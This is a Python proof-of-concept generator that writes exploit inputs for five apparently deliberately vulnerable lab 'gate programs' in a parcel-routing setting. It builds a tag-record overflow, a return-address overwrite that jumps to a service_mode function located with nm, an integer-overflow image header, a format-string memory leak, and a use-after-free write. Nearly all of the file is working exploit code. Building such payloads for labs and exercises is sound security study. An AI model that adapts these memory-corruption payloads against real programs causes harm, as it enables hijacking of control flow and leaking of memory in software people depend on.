#!/usr/bin/env python3
"""Make a proof for one of the four gate programs. Bench only: none of
them contains code of its own. They change a value, read a value, or
call a function that's already in the program.

  ./proof.py lane       FILE    a label that chooses its own lane
  ./proof.py label      FILE    a label that starts the service mode
  ./proof.py logo       FILE    a logo that changes the van
  ./proof.py note       FILE    a note that reads the program's memory
  ./proof.py close      FILE    a lane that's used after it was closed
     -f PROGRAM   take the address of service_mode from this file
"""
import subprocess
import sys

DEFAULT = {"label": "bin/2019/tagread", "close": "bin/2019/lanes"}


def crc16(data):
    c = 0xffff
    for b in data:
        c ^= b << 8
        for _ in range(8):
            c = (c << 1 ^ 0x1021 if c & 0x8000 else c << 1) & 0xffff
    return c


def scan(dest, lane):
    body = b"TG\x03" + b"\x01\x0aCVL-POC033" + bytes([2, 1, lane])
    body += bytes([3, len(dest)]) + dest
    return body + crc16(body).to_bytes(2, "big")


def address(program):
    out = subprocess.run(["nm", program], capture_output=True, text=True)
    return [int(x.split()[0], 16) for x in out.stdout.splitlines()
            if x.endswith(" service_mode")][0].to_bytes(8, "little")


def proof(kind, program=None):
    if kind == "lane":                      # 32 letters, then the lane
        return scan(b"NORTH DOCK, GATE FOUR, HALL TWO," + b"\x04", 3)
    if kind == "label":                     # letters, then the address
        program = program or DEFAULT[kind]
        n = 48 if "arm64" in program else 56
        return scan(b"A" * n + address(program), 3)
    if kind == "logo":                      # 256 x 257 needs 65,792 bytes
        dots = b"#" * 264 + b"\x31" + bytes(7) + b"load into van 3\0"
        return b"LG" + (256).to_bytes(2, "little") \
            + (257).to_bytes(2, "little") + dots
    if kind == "note":
        return b"%p " * 30 + b"\n"
    if kind == "close":                     # 24 letters, then the address
        return b"open 3\nclose 3\nnote " + b"A" * 24 \
            + address(program or DEFAULT[kind]) + b"\ntest 3\n"
    sys.exit(__doc__)


if __name__ == "__main__":
    a = sys.argv[1:]
    prog = None
    if "-f" in a:
        i = a.index("-f")
        prog = a[i + 1]
        del a[i:i + 2]
    if len(a) != 2:
        sys.exit(__doc__)
    open(a[1], "wb").write(proof(a[0], prog))
